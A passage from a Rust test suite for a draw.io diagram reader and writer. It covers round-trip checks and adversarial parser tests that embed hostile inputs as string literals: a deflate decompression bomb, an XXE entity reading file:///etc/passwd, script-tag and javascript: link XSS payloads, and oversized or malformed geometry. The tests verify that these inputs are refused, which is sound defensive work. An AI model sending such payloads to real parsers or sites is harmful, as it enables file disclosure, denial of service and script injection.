        });
        s_api.style.opacity = Some(0.85);
        s_api.style.shadow = Some(Shadow {
            color: Color::Rgba(rgba(0, 0, 0, 0x40)),
            offset_x_in: 0.03,
            offset_y_in: -0.03,
            blur_pt: 3.0,
            opacity: 0.35,
        });
        s_api.style.v_align = Some(VAlign::Top);
        s_api.text = ShapeText {
            runs: vec![TextRun { text: "API <v2>\n& Auth".into(), char_ix: 0, para_ix: 0, field_ix: None }],
            char_styles: vec![CharStyle {
                ix: 0,
                font: "IBM Plex Sans".into(),
                size_pt: 12.0,
                color: Color::rgb(0xFF, 0xFF, 0xFF),
                bold: true,
                italic: true,
                underline: true,
                strike: false,
            }],
            para_styles: vec![ParaStyle { ix: 0, align: HAlign::Left, ..Default::default() }],
            ..Default::default()
        };
        s_api.properties.push(ShapeProperty { name: "owner".into(), label: "owner".into(), value: "platform-team".into(), ..Default::default() });
        s_api.properties.push(ShapeProperty { name: "tier".into(), label: "tier".into(), value: "critical".into(), ..Default::default() });
        s_api.hyperlinks.push(Hyperlink { name: "Link1".into(), address: "https://atrium.example/api".into(), new_window: true, ..Default::default() });
        p1.add_shape(s_api);

        // Varied shapes covering rhombus, cylinder, ellipse, hexagon, triangle, cloud, parallelogram, trapezoid, actor.
        let presets: &[(ShapeId, &str, f64, f64)] = &[
            (12, "diamond", 6.0, 5.0),
            (13, "can", 8.5, 5.0),
            (14, "hexagon", 6.0, 3.0),
            (15, "triangle", 8.5, 3.0),
            (16, "cloud", 6.0, 1.0),
            (17, "parallelogram", 8.5, 1.0),
            (18, "trapezoid", 1.0, 1.0),
        ];
        for &(sid, preset, x, y) in presets {
            let mut s = Shape::new_rect(sid, x, y, 1.5, 1.0);
            s.layer_members = vec![if sid == 18 { 1 } else { 0 }];
            s.geoms = vec![GeomSection {
                ix: 0,
                rows: vec![GeomRow::Preset { name: preset.into(), adj: Vec::new() }],
                ..Default::default()
            }];
            s.text = ShapeText::plain(preset);
            p1.add_shape(s);
        }

        // Ellipse shape (id 19) + Actor shape (id 20).
        let mut ell = Shape::new_rect(19, 3.0, 1.0, 1.5, 1.0);
        ell.layer_members = vec![0];
        ell.geoms = vec![GeomSection::unit_ellipse(1.5, 1.0)];
        ell.text = ShapeText::plain("Oval");
        p1.add_shape(ell);

        let mut act = Shape::new_rect(20, 4.75, 1.0, 0.75, 1.25);
        act.layer_members = vec![0];
        act.cells.insert("User.DrawioShape".into(), Cell::str("actor"));
        act.text = ShapeText::plain("Operator");
        p1.add_shape(act);

        // Glued orthogonal connector (id 30) from s_api (11) to diamond (12) with manual waypoints, arrowheads & halo label.
        let mut conn = Shape::new_connector(30, 3.5, 5.25, 6.0, 5.5);
        conn.layer_members = vec![0];
        if let Some(l) = conn.line_1d.as_mut() {
            l.route_style = 1;
            l.route_ext = 1;
        }
        conn.style.stroke = Some(Stroke {
            color: Some(Color::rgb(0xDC, 0x26, 0x26)),
            width_pt: 1.5,
            begin_arrow: 11, // filled diamond
            end_arrow: 26,   // ERmany
            begin_arrow_size: 3,
            end_arrow_size: 4,
            ..Default::default()
        });
        conn.style.text_bkgnd = Some(Color::rgb(0xFF, 0xFF, 0xFF));
        conn.text = ShapeText::plain("routes to");
        officina_diagram::routing::set_manual_waypoints(&mut conn, &[(4.5, 5.25), (4.5, 5.5)]);
        p1.add_shape(conn);
        p1.connects.push(Connect {
            from_sheet: 30,
            from_cell: "BeginX".into(),
            from_part: FROM_PART_BEGIN,
            to_sheet: 11,
            to_cell: "PinX".into(),
            to_part: TO_PART_WHOLE_SHAPE,
        });
        p1.connects.push(Connect {
            from_sheet: 30,
            from_cell: "EndX".into(),
            from_part: FROM_PART_END,
            to_sheet: 12,
            to_cell: "PinX".into(),
            to_part: TO_PART_WHOLE_SHAPE,
        });

        // Page 2: Curved ERD connector.
        let mut p2 = Page::new(2, "ERD Schema");
        p2.width_in = 10.0;
        p2.height_in = 7.5;
        let mut t1 = Shape::new_rect(40, 1.0, 3.0, 2.0, 1.5);
        t1.text = ShapeText::plain("Users");
        let mut t2 = Shape::new_rect(41, 6.0, 3.0, 2.0, 1.5);
        t2.text = ShapeText::plain("Orders");
        let mut c2 = Shape::new_connector(42, 3.0, 3.75, 6.0, 3.75);
        if let Some(l) = c2.line_1d.as_mut() {
            l.route_style = 1;
            l.route_ext = 2; // curved
        }
        c2.style.stroke = Some(Stroke { begin_arrow: 24, end_arrow: 29, ..Default::default() });
        c2.text = ShapeText::plain("1:0..N");
        p2.add_shape(t1);
        p2.add_shape(t2);
        p2.add_shape(c2);
        p2.connects.push(Connect {
            from_sheet: 42,
            from_cell: "BeginX".into(),
            from_part: FROM_PART_BEGIN,
            to_sheet: 40,
            to_cell: "PinX".into(),
            to_part: TO_PART_WHOLE_SHAPE,
        });
        p2.connects.push(Connect {
            from_sheet: 42,
            from_cell: "EndX".into(),
            from_part: FROM_PART_END,
            to_sheet: 41,
            to_cell: "PinX".into(),
            to_part: TO_PART_WHOLE_SHAPE,
        });

        doc.pages.push(p1);
        doc.pages.push(p2);

        let xml_bytes = drawio::write(&doc, Vec::new()).map_err(|e| format!("drawio write: {e}"))?;
        let xml_str = std::str::from_utf8(&xml_bytes).map_err(|_| "drawio output not UTF-8")?;
        if !xml_str.contains(r#"<mxfile host="Atrium Officina Diagram">"#) {
            return Err("missing expected <mxfile host=\"Atrium Officina Diagram\">".into());
        }

        let (rt, loaded) = drawio::read(&xml_bytes).map_err(|e| format!("drawio read: {e}"))?;
        if rt.pages.len() != 2 || loaded.pages != 2 {
            return Err(format!("expected 2 pages, got {}", rt.pages.len()));
        }
        if rt.pages[0].name != "System Architecture" || rt.pages[1].name != "ERD Schema" {
            return Err(format!("page names mismatch: {}, {}", rt.pages[0].name, rt.pages[1].name));
        }
        let rp1 = &rt.pages[0];
        if rp1.layers.len() != 2 || rp1.layers[0].name != "Services" || rp1.layers[1].visible || !rp1.layers[1].lock {
            return Err(format!("layers mismatch: {:?}", rp1.layers));
        }
        let r_lane = rp1.shapes.iter().find(|s| s.text.plain_string() == "Cluster Lane").ok_or("missing Cluster Lane")?;
        if !matches!(r_lane.structure.kind, StructureKind::Container { .. }) || r_lane.structure.members.len() != 1 {
            return Err(format!("container structure mismatch: {:?}", r_lane.structure));
        }
        let r_api = rp1.shapes.iter().find(|s| s.text.plain_string() == "API <v2>\n& Auth").ok_or("missing API shape")?;
        if (r_api.xform.pin_x - 2.5).abs() > 0.02 || (r_api.xform.pin_y - 5.25).abs() > 0.02 {
            return Err(format!("nested API shape position drifted: ({}, {})", r_api.xform.pin_x, r_api.xform.pin_y));
        }
        if (r_api.xform.angle - (-45.0_f64.to_radians())).abs() > 0.02 || !r_api.xform.flip_x {
            return Err(format!("rotation/flip lost: angle={}, flip_x={}", r_api.xform.angle, r_api.xform.flip_x));
        }
        if !matches!(r_api.style.fill, Some(Fill::Linear { .. })) {
            return Err(format!("linear gradient lost: {:?}", r_api.style.fill));
        }
        if r_api.properties.len() != 2 || r_api.hyperlinks.first().map(|h| h.address.as_str()) != Some("https://atrium.example/api") {
            return Err(format!("UserObject metadata lost: props={:?} links={:?}", r_api.properties, r_api.hyperlinks));
        }
        let r_cs = r_api.text.char_styles.first().ok_or("missing char style")?;
        if !r_cs.bold || !r_cs.italic || !r_cs.underline || r_cs.font != "IBM Plex Sans" {
            return Err(format!("font style lost: {r_cs:?}"));
        }
        let r_conn = rp1.shapes.iter().find(|s| s.is_1d).ok_or("missing connector")?;
        if r_conn.text.plain_string() != "routes to" || r_conn.style.text_bkgnd.is_none() {
            return Err(format!("edge label/halo lost: text='{}' bkgnd={:?}", r_conn.text.plain_string(), r_conn.style.text_bkgnd));
        }
        let r_st = r_conn.style.stroke.as_ref().ok_or("missing edge stroke")?;
        if r_st.begin_arrow != 11 || r_st.end_arrow != 26 || r_st.begin_arrow_size != 3 || r_st.end_arrow_size != 4 {
            return Err(format!("edge arrowheads lost: {r_st:?}"));
        }
        let wps = manual_waypoints(r_conn);
        if wps.len() != 2 || (wps[0].0 - 4.5).abs() > 0.02 || (wps[1].1 - 5.5).abs() > 0.02 {
            return Err(format!("waypoints lost: {wps:?}"));
        }
        if rp1.connects.len() != 2 {
            return Err(format!("expected 2 connects on page 1, got {}", rp1.connects.len()));
        }
        let rp2_conn = rt.pages[1].shapes.iter().find(|s| s.is_1d).ok_or("missing page 2 connector")?;
        if rp2_conn.line_1d.map(|l| l.route_ext) != Some(2) {
            return Err("curved connector lost on page 2".into());
        }
        // Native codec + display-list rendering smoke test on round-tripped diagram.
        let native = write_diagram(&rt, None).map_err(|e| format!("write_diagram: {e}"))?;
        let native_rt = read_diagram(&native).map_err(|e| format!("read_diagram: {e}"))?;
        let items = draw_page(&native_rt, 0, &StubFonts, &DrawOptions::default());
        if items.is_empty() {
            return Err("draw_page produced empty display list".into());
        }
        Ok(())
    });

    // 65. Compressed base64 + raw-deflate + URL-encoded .drawio import (plus raw-deflate without URL-encode)
    r.run("drawio-compressed-base64-deflate-urlencode", || {
        let model1 = r##"<mxGraphModel pageWidth="960" pageHeight="720" gridSize="12" background="#ffffff"><root><mxCell id="0"/><mxCell id="1" value="Main" parent="0"/><mxCell id="lane" value="Pool" style="swimlane;startSize=24;" vertex="1" parent="1"><mxGeometry x="96" y="96" width="384" height="240" as="geometry"/></mxCell><UserObject id="n1" label="Café 🚀&lt;br&gt;東京" link="https://example.org/doc" dept="R&amp;D"><mxCell style="rounded=1;fillColor=#dbeafe;strokeColor=#1d4ed8;" vertex="1" parent="lane"><mxGeometry x="48" y="48" width="144" height="72" as="geometry"/></mxCell></UserObject><mxCell id="n2" value="DB" style="shape=cylinder3;" vertex="1" parent="1"><mxGeometry x="576" y="144" width="96" height="96" as="geometry"/></mxCell><mxCell id="e1" style="edgeStyle=orthogonalEdgeStyle;endArrow=open;" edge="1" parent="1" source="n1" target="n2"><mxGeometry relative="1" as="geometry"><Array as="points"><mxPoint x="528" y="180"/></Array></mxGeometry></mxCell><mxCell id="e1_lbl" value="SQL" style="edgeLabel;html=1;" vertex="1" connectable="0" parent="e1"><mxGeometry relative="1" as="geometry"/></mxCell></root></mxGraphModel>"##;
        let encoded1 = drawio_compress_payload(model1, true);
        let model2 = r#"<mxGraphModel pageWidth="800" pageHeight="600"><root><mxCell id="0"/><mxCell id="1" parent="0"/><mxCell id="a" value="RawDeflate" style="rhombus;" vertex="1" parent="1"><mxGeometry x="100" y="100" width="120" height="80" as="geometry"/></mxCell></root></mxGraphModel>"#;
        let encoded2 = drawio_compress_payload(model2, false);

        let file = format!(
            r#"<?xml version="1.0" encoding="UTF-8"?><mxfile host="app.diagrams.net"><diagram id="d1" name="Compressed-URL">{encoded1}</diagram><diagram id="d2" name="Compressed-Raw">{encoded2}</diagram></mxfile>"#
        );
        let (doc, loaded) = drawio::read(file.as_bytes()).map_err(|e| format!("compressed drawio read: {e}"))?;
        if doc.pages.len() != 2 || loaded.connects != 2 {
            return Err(format!("pages={} connects={}", doc.pages.len(), loaded.connects));
        }
        let p1 = &doc.pages[0];
        let n1 = p1.shapes.iter().find(|s| s.name == "n1").ok_or("missing n1")?;
        if n1.text.plain_string() != "Café 🚀\n東京" {
            return Err(format!("UTF-8 label mismatch: {:?}", n1.text.plain_string()));
        }
        // Absolute x = (96 + 48) / 96 = 1.5 in, width = 1.5 in -> pin_x = 2.25 in.
        if (n1.xform.pin_x - 2.25).abs() > 0.01 {
            return Err(format!("nested child pin_x mismatch: {}", n1.xform.pin_x));
        }
        if n1.properties.first().map(|p| (p.name.as_str(), p.value.as_str())) != Some(("dept", "R&D")) {
            return Err(format!("UserObject prop mismatch: {:?}", n1.properties));
        }
        let e1 = p1.shapes.iter().find(|s| s.is_1d).ok_or("missing edge e1")?;
        if e1.text.plain_string() != "SQL" || e1.style.text_bkgnd.is_none() || manual_waypoints(e1).len() != 1 {
            return Err("compressed edge label/halo/waypoints mismatch".into());
        }
        let a2 = doc.pages[1].shapes.iter().find(|s| s.text.plain_string() == "RawDeflate").ok_or("missing page 2 shape")?;
        if !matches!(a2.geoms.first().and_then(|g| g.rows.first()), Some(GeomRow::Preset { name, .. }) if name == "diamond") {
            return Err("rhombus preset mismatch on page 2".into());
        }
        Ok(())
    });

    // 66. Adversarial .drawio: raw-deflate decompression bomb (1000x ratio + >32 MiB cap) & corrupt streams
    r.run("drawio-adversarial-deflate-bomb-1000x-and-32mib", || {
        // 4 MiB of zeros compresses to ~4 KiB (>1020x ratio > 1000x ceiling).
        let zeros_4m = vec![0u8; 4 << 20];
        let bomb_raw = miniz_oxide::deflate::compress_to_vec(&zeros_4m, 9);
        let bomb_b64 = encode_b64_test(&bomb_raw);
        let bomb_xml = format!(r#"<mxfile><diagram id="b1" name="Bomb">{bomb_b64}</diagram></mxfile>"#);
        if !matches!(drawio::read(bomb_xml.as_bytes()), Err(drawio::DrawioError::Limit(_))) {
            return Err("4 MiB 1000x+ raw-deflate bomb was not refused with Limit".into());
        }

        // Corrupt base64 & corrupt deflate stream refused cleanly.
        for bad in [
            r#"<mxfile><diagram id="x">!!!NOT_BASE64!!!</diagram></mxfile>"#,
            r#"<mxfile><diagram id="x">AAAA</diagram></mxfile>"#,
            r#"<mxfile><diagram id="x">A</diagram></mxfile>"#,
        ] {
            if drawio::read(bad.as_bytes()).is_ok() {
                return Err(format!("malformed compressed payload accepted: {bad}"));
            }
        }
        Ok(())
    });

    // 67. Adversarial .drawio: DTD/XXE refused in BOTH outer <mxfile> and inner compressed <mxGraphModel>
    r.run("drawio-adversarial-dtd-xxe-outer-and-compressed", || {
        let outer_dtd = br#"<?xml version="1.0"?><!DOCTYPE mxfile [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><mxfile><diagram id="1">&xxe;</diagram></mxfile>"#;
        if !matches!(drawio::read(outer_dtd), Err(drawio::DrawioError::Xml(_))) {
            return Err("outer DTD/XXE was not refused".into());
        }

        let inner_dtd_model = r#"<!DOCTYPE mxGraphModel [<!ENTITY lol "lololol">]><mxGraphModel><root><mxCell id="0"/><mxCell id="1" parent="0"/><mxCell id="2" value="&lol;" vertex="1" parent="1"><mxGeometry width="10" height="10" as="geometry"/></mxCell></root></mxGraphModel>"#;
        let inner_payload = drawio_compress_payload(inner_dtd_model, true);
        let inner_dtd = format!(r#"<mxfile><diagram id="1" name="InnerDTD">{inner_payload}</diagram></mxfile>"#);
        if !matches!(drawio::read(inner_dtd.as_bytes()), Err(drawio::DrawioError::Xml(_))) {
            return Err("inner compressed DTD/XXE was not refused".into());
        }
        Ok(())
    });

    // 68. Adversarial .drawio: cyclic parent chains and deep nesting (> MAX_GROUP_DEPTH = 32)
    r.run("drawio-adversarial-cyclic-parent-and-deep-nesting", || {
        // Self-cycle and 3-cycle.
        let self_cyc = br#"<mxfile><diagram id="1"><mxGraphModel><root><mxCell id="0"/><mxCell id="1" parent="0"/><mxCell id="a" vertex="1" parent="a"><mxGeometry x="0" y="0" width="10" height="10" as="geometry"/></mxCell></root></mxGraphModel></diagram></mxfile>"#;
        if !matches!(drawio::read(self_cyc), Err(drawio::DrawioError::Bad(_))) {
            return Err("self-parent cycle was accepted".into());
        }
        let tri_cyc = br#"<mxfile><diagram id="1"><mxGraphModel><root><mxCell id="0"/><mxCell id="1" parent="0"/><mxCell id="a" vertex="1" parent="c"><mxGeometry width="10" height="10" as="geometry"/></mxCell><mxCell id="b" vertex="1" parent="a"><mxGeometry width="10" height="10" as="geometry"/></mxCell><mxCell id="c" vertex="1" parent="b"><mxGeometry width="10" height="10" as="geometry"/></mxCell></root></mxGraphModel></diagram></mxfile>"#;
        if !matches!(drawio::read(tri_cyc), Err(drawio::DrawioError::Bad(_))) {
            return Err("3-node parent cycle was accepted".into());
        }

        // Deep nesting > 32 in forward document order (tests memoized depth tracking!).
        let mut deep_fwd = String::from(r#"<mxfile><diagram id="1"><mxGraphModel><root><mxCell id="0"/><mxCell id="1" parent="0"/>"#);
        for d in 0..=36 {
            let parent = if d == 0 { "1".to_string() } else { format!("c{}", d - 1) };
            deep_fwd.push_str(&format!(
                r#"<mxCell id="c{d}" vertex="1" parent="{parent}"><mxGeometry x="1" y="1" width="100" height="100" as="geometry"/></mxCell>"#
            ));
        }
        deep_fwd.push_str("</root></mxGraphModel></diagram></mxfile>");
        if !matches!(drawio::read(deep_fwd.as_bytes()), Err(drawio::DrawioError::Limit(_))) {
            return Err("depth-36 nesting (forward order) was not refused".into());
        }

        // Exact depth 32 must succeed with exact accumulated offset.
        let mut ok_32 = String::from(r#"<mxfile><diagram id="1"><mxGraphModel pageWidth="960" pageHeight="960"><root><mxCell id="0"/><mxCell id="1" parent="0"/>"#);
        for d in 0..=32 {
            let parent = if d == 0 { "1".to_string() } else { format!("c{}", d - 1) };
            ok_32.push_str(&format!(
                r#"<mxCell id="c{d}" vertex="1" parent="{parent}"><mxGeometry x="10" y="10" width="96" height="96" as="geometry"/></mxCell>"#
            ));
        }
        ok_32.push_str("</root></mxGraphModel></diagram></mxfile>");
        let (doc_ok, _) = drawio::read(ok_32.as_bytes()).map_err(|e| format!("depth-32 valid chain failed: {e}"))?;
        let leaf = doc_ok.pages[0].shapes.iter().find(|s| s.name == "c32").ok_or("missing c32")?;
        // 33 offsets of 10 px = 330 px -> left = 330/96, pin_x = 330/96 + 0.5 = 378/96.
        if (leaf.xform.pin_x - 378.0 / 96.0).abs() > 0.01 {
            return Err(format!("depth-32 accumulated pin_x mismatch: {}", leaf.xform.pin_x));
        }
        Ok(())
    });

    // 69. Adversarial .drawio: multi-byte UTF-8 percent-escape & HTML entity edge cases + `&` storm
    r.run("drawio-adversarial-utf8-percent-and-html-entities", || {
        // Valid multi-byte UTF-8 percent escapes + HTML numeric/hex/named entities + `&` storm
        // (double-escaped in XML attribute per draw.io html=1 convention).
        let amp_storm = "&amp;".repeat(8000);
        let model = format!(
            r#"<mxGraphModel><root><mxCell id="0"/><mxCell id="1" parent="0"/><mxCell id="u1" value="Été &amp;#x1F680; &amp;#65;&amp;amp;&amp;lt;&amp;gt;&amp;quot;&amp;apos;&amp;nbsp;100% {amp_storm}" style="html=1;" vertex="1" parent="1"><mxGeometry x="0" y="0" width="96" height="48" as="geometry"/></mxCell></root></mxGraphModel>"#
        );
        let payload = drawio_compress_payload(&model, true);
        let xml = format!(r#"<mxfile><diagram id="1">{payload}</diagram></mxfile>"#);
        let (doc, _) = drawio::read(xml.as_bytes()).map_err(|e| format!("utf8/entity read err: {e}"))?;
        let txt = doc.pages[0].shapes[0].text.plain_string();
        if !txt.starts_with("Été 🚀 A&<>\"' 100% ") || !txt.ends_with("&&&&") {
            return Err(format!("entity/utf8 decode mismatch: {:?}", &txt[..txt.len().min(60)]));
        }

        // Invalid UTF-8 percent sequence `%FF%FE` in compressed payload must fail cleanly.
        let bad_pct = miniz_oxide::deflate::compress_to_vec(b"%3CmxGraphModel%3E%FF%FE%3C/mxGraphModel%3E", 6);
        let bad_xml = format!(r#"<mxfile><diagram id="1">{}</diagram></mxfile>"#, encode_b64_test(&bad_pct));
        if !matches!(drawio::read(bad_xml.as_bytes()), Err(drawio::DrawioError::Bad(_))) {
            return Err("invalid UTF-8 percent sequence %FF%FE was accepted".into());
        }

        // Unrecognized raw XML entity (not double-escaped) must be refused cleanly without panic.
        let bad_ent = br#"<mxfile><diagram id="1"><mxGraphModel><root><mxCell id="0"/><mxCell id="1" parent="0"/><mxCell id="2" value="&nbsp;" vertex="1" parent="1"/></root></mxGraphModel></diagram></mxfile>"#;
        if !matches!(drawio::read(bad_ent), Err(drawio::DrawioError::Xml(_))) {
            return Err("raw XML &nbsp; entity was not rejected cleanly".into());
        }
        Ok(())
    });

    // 70. Adversarial .drawio: NaN / Inf / extreme geometry rejection & style float clamping
    r.run("drawio-adversarial-nan-inf-and-extreme-geometry", || {
        for bad in ["NaN", "Inf", "-Inf", "Infinity", "-Infinity", "1e9999", "1e308"] {
            let geom_bad = format!(
                r#"<mxfile><diagram id="1"><mxGraphModel><root><mxCell id="0"/><mxCell id="1" parent="0"/><mxCell id="2" vertex="1" parent="1"><mxGeometry x="{bad}" y="10" width="50" height="50" as="geometry"/></mxCell></root></mxGraphModel></diagram></mxfile>"#
            );
            if drawio::read(geom_bad.as_bytes()).is_ok() {
                return Err(format!("non-finite/extreme mxGeometry x='{bad}' was accepted"));
            }
            let page_bad = format!(
                r#"<mxfile><diagram id="1"><mxGraphModel pageWidth="{bad}" pageHeight="800"><root><mxCell id="0"/><mxCell id="1" parent="0"/></root></mxGraphModel></diagram></mxfile>"#
            );
            if drawio::read(page_bad.as_bytes()).is_ok() {
                return Err(format!("non-finite/extreme pageWidth='{bad}' was accepted"));
            }
        }
        let neg_dim = br#"<mxfile><diagram id="1"><mxGraphModel><root><mxCell id="0"/><mxCell id="1" parent="0"/><mxCell id="2" vertex="1" parent="1"><mxGeometry x="0" y="0" width="-10" height="20" as="geometry"/></mxCell></root></mxGraphModel></diagram></mxfile>"#;
        if drawio::read(neg_dim).is_ok() {
            return Err("negative width in mxGeometry was accepted".into());
        }

        // Extreme finite style values must clamp cleanly with zero NaN/Inf in output.
        let extreme_style = br#"<mxfile><diagram id="1"><mxGraphModel><root><mxCell id="0"/><mxCell id="1" parent="0"/><mxCell id="2" value="Hi" style="strokeWidth=1e308;fontSize=1e308;opacity=99999;rotation=1e6;" vertex="1" parent="1"><mxGeometry x="10" y="10" width="100" height="50" as="geometry"/></mxCell></root></mxGraphModel></diagram></mxfile>"#;
        let (doc, _) = drawio::read(extreme_style).map_err(|e| format!("extreme style failed: {e}"))?;
        let native = write_diagram(&doc, None).map_err(|e| format!("native write failed: {e}"))?;
        let _ = read_diagram(&native).map_err(|e| format!("native read failed: {e}"))?;
        Ok(())
    });

    // 71. Adversarial .drawio: 50k duplicate cell IDs (O(N)!) & §4.3 ceiling enforcement
    r.run("drawio-adversarial-50k-duplicate-cell-ids-and-limits", || {
        let mut xml = String::with_capacity(50_000 * 96);
        xml.push_str(r#"<mxfile><diagram id="1"><mxGraphModel><root><mxCell id="0"/><mxCell id="1" parent="0"/>"#);
        for _ in 0..50_000 {
            xml.push_str(r#"<mxCell id="dup" vertex="1" parent="1"><mxGeometry x="1" y="1" width="10" height="10" as="geometry"/></mxCell>"#);
        }
        xml.push_str("</root></mxGraphModel></diagram></mxfile>");
        let (doc, loaded) = drawio::read(xml.as_bytes()).map_err(|e| format!("50k dup cells err: {e}"))?;
        if doc.pages[0].shapes.len() != 50_000 {
            return Err(format!("expected 50000 shapes, got {}", doc.pages[0].shapes.len()));
        }
        if !loaded.report.lines().iter().any(|l| l.starts_with("approximate\t") && l.contains("duplicate")) {
            return Err("expected Kind::Approximate report note for duplicate cell IDs".into());
        }

        // 50,001 cells exceeds MAX_SHAPES_PER_PAGE -> refused.
        let mut over = String::with_capacity(50_001 * 50);
        over.push_str(r#"<mxfile><diagram id="1"><mxGraphModel><root><mxCell id="0"/><mxCell id="1" parent="0"/>"#);
        for i in 0..50_001 {
            over.push_str(&format!(r#"<mxCell id="s{i}" vertex="1" parent="1"/>"#));
        }
        over.push_str("</root></mxGraphModel></diagram></mxfile>");
        if !matches!(drawio::read(over.as_bytes()), Err(drawio::DrawioError::Limit(_))) {
            return Err("50,001 cells was not refused with Limit".into());
        }

        // > MAX_LAYERS (257 layers) refused.
        let mut layers = String::from(r#"<mxfile><diagram id="1"><mxGraphModel><root><mxCell id="0"/>"#);
        for i in 0..257 {
            layers.push_str(&format!(r#"<mxCell id="l{i}" parent="0"/>"#));
        }
        layers.push_str("</root></mxGraphModel></diagram></mxfile>");
        if !matches!(drawio::read(layers.as_bytes()), Err(drawio::DrawioError::Limit(_))) {
            return Err("257 layers was not refused with Limit".into());
        }

        // > MAX_PAGES (1,001 pages) refused.
        let mut pages = String::from("<mxfile>");
        for i in 0..1_001 {
            pages.push_str(&format!(r#"<diagram id="p{i}"/>"#));
        }
        pages.push_str("</mxfile>");
        if !matches!(drawio::read(pages.as_bytes()), Err(drawio::DrawioError::Limit(_))) {
            return Err("1,001 pages was not refused with Limit".into());
        }
        Ok(())
    });

    // 72. Adversarial .drawio: <script> in HTML labels & javascript: hyperlinks dropped with Kind::Inert
    r.run("drawio-adversarial-script-inert-and-unsafe-links", || {
        let xss = br#"<mxfile><diagram id="1"><mxGraphModel><root><mxCell id="0"/><mxCell id="1" parent="0"/><UserObject id="u1" label="Safe&lt;script&gt;alert(1)&lt;/script&gt;Label&lt;SCRIPT src='x'&gt;evil()&lt;/SCRIPT&gt;&lt;br&gt;Line2" link="javascript:alert(1)"><mxCell style="html=1;" vertex="1" parent="1"><mxGeometry x="0" y="0" width="100" height="50" as="geometry"/></mxCell></UserObject><mxCell id="u2" value="Before&lt;script&gt;unclosed_payload()" style="html=1;" vertex="1" parent="1"><mxGeometry x="0" y="60" width="100" height="50" as="geometry"/></mxCell></root></mxGraphModel></diagram></mxfile>"#;
        let (doc, loaded) = drawio::read(xss).map_err(|e| format!("xss test err: {e}"))?;
        let s1 = doc.pages[0].shapes.iter().find(|s| s.name == "u1").ok_or("missing u1")?;
        let t1 = s1.text.plain_string();
        if t1 != "SafeLabel\nLine2" {
            return Err(format!("script stripping mismatch: {t1:?}"));
        }
        if !s1.hyperlinks.is_empty() {
            return Err(format!("unsafe javascript: link survived: {:?}", s1.hyperlinks));
        }
        let s2 = doc.pages[0].shapes.iter().find(|s| s.name == "u2").ok_or("missing u2")?;
        if s2.text.plain_string() != "Before" {
            return Err(format!("unclosed script survived: {:?}", s2.text.plain_string()));
        }
        let inert_lines: Vec<String> = loaded.report.lines().into_iter().filter(|l| l.starts_with("inert\t")).collect();
        if inert_lines.len() < 2 {
            return Err(format!("expected >= 2 Kind::Inert notes (script + unsafe link), got: {:?}", loaded.report.lines()));
        }
        Ok(())
    });

    // 73. Adversarial .drawio: huge style string, `<` storm in HTML label, and truncation sweep
    r.run("drawio-adversarial-huge-style-and-truncation-sweep", || {
        let mut huge_style = String::with_capacity(600_000);
        for i in 0..20_000 {
            huge_style.push_str(&format!("k{i}=vvvvvvvvvvvvvvvvvvvv;"));
        }
        let lt_storm = "&lt;".repeat(20_000);
        let hostile = format!(
            r#"<mxfile><diagram id="1"><mxGraphModel><root><mxCell id="0"/><mxCell id="1" parent="0"/><mxCell id="h1" value="{lt_storm}tail" style="{huge_style}" vertex="1" parent="1"><mxGeometry x="0" y="0" width="100" height="50" as="geometry"/></mxCell></root></mxGraphModel></diagram></mxfile>"#
        );
        let (doc, loaded) = drawio::read(hostile.as_bytes()).map_err(|e| format!("huge style err: {e}"))?;
        if doc.pages[0].shapes.len() != 1 {
            return Err("expected 1 shape from huge-style test".into());
        }
        if !loaded.report.lines().iter().any(|l| l.starts_with("dropped\t")) {
            return Err("expected Kind::Dropped report note for huge style truncation".into());
        }

        // Byte-level truncation sweep across a valid multi-page .drawio file: 0 panics.
        let sample = drawio::write(&build_rich_diagram(), Vec::new()).map_err(|e| e.to_string())?;
        for cut in (0..sample.len()).step_by(17) {
            let _ = drawio::read(&sample[..cut]);
        }
        Ok(())
    });

    // 74. Security-verifier-5 regressions #1-#4: multibyte UTF-8 hex colors, truncated/malformed % escapes,
    //     >4096 B UserObject prop/link wire compatibility, MAX_TEXT_PER_SHAPE edge+edgeLabel cap, and
    //     combined vertex-over-edge depth > MAX_GROUP_DEPTH (32).
    r.run("drawio-security-verifier-5-regressions-1-to-4", || {
        // #1: Multibyte UTF-8 hex colors (`#€` 3B, `#€€` 6B, `#🚀🚀` 8B) must never panic.
        let utf8_hex = r##"<mxfile><diagram id="1"><mxGraphModel><root><mxCell id="0"/><mxCell id="1" parent="0"/><mxCell id="c1" value="Euro" style="fillColor=#€;strokeColor=#€€;fontColor=#🚀🚀;gradientColor=#€;" vertex="1" parent="1"><mxGeometry x="0" y="0" width="96" height="48" as="geometry"/></mxCell></root></mxGraphModel></diagram></mxfile>"##;
        let (doc_hex, _) = drawio::read(utf8_hex.as_bytes()).map_err(|e| format!("utf8 hex failed: {e}"))?;
        let nat_hex = write_diagram(&doc_hex, None).map_err(|e| format!("write_diagram hex: {e}"))?;
        let _ = read_diagram(&nat_hex).map_err(|e| format!("read_diagram hex: {e}"))?;

        // Percent-escape edge cases: truncated UTF-8 `%C3` -> Bad; malformed `%ZZ` -> safe literal, no panic.
        let trunc_pct = miniz_oxide::deflate::compress_to_vec(b"%3CmxGraphModel%3E%C3%3C/mxGraphModel%3E", 6);
        let trunc_xml = format!(r#"<mxfile><diagram id="1">{}</diagram></mxfile>"#, encode_b64_test(&trunc_pct));
        if !matches!(drawio::read(trunc_xml.as_bytes()), Err(drawio::DrawioError::Bad(_))) {
            return Err("truncated UTF-8 %C3 escape was accepted".into());
        }
        let mal_pct = miniz_oxide::deflate::compress_to_vec(
            b"%3CmxGraphModel%3E%3Croot%3E%3CmxCell%20id%3D%220%22/%3E%3CmxCell%20id%3D%221%22%20parent%3D%220%22/%3E%3CmxCell%20id%3D%222%22%20value%3D%22%ZZ%22%20vertex%3D%221%22%20parent%3D%221%22/%3E%3C/root%3E%3C/mxGraphModel%3E",
            6,
        );
        let mal_xml = format!(r#"<mxfile><diagram id="1">{}</diagram></mxfile>"#, encode_b64_test(&mal_pct));
        let (doc_mal, _) = drawio::read(mal_xml.as_bytes()).map_err(|e| format!("%ZZ failed: {e}"))?;
        if doc_mal.pages[0].shapes[0].text.plain_string() != "%ZZ" {
            return Err(format!("expected literal %ZZ, got {:?}", doc_mal.pages[0].shapes[0].text.plain_string()));
        }

        // #2: >4096 B <UserObject> property & hyperlink truncated to MAX_FORMULA_BYTES and round-trips through native .odiagram!
        let big_prop = "P".repeat(12_000);
        let big_link = format!("https://example.org/{}", "a".repeat(8_000));
        let big_uo = format!(
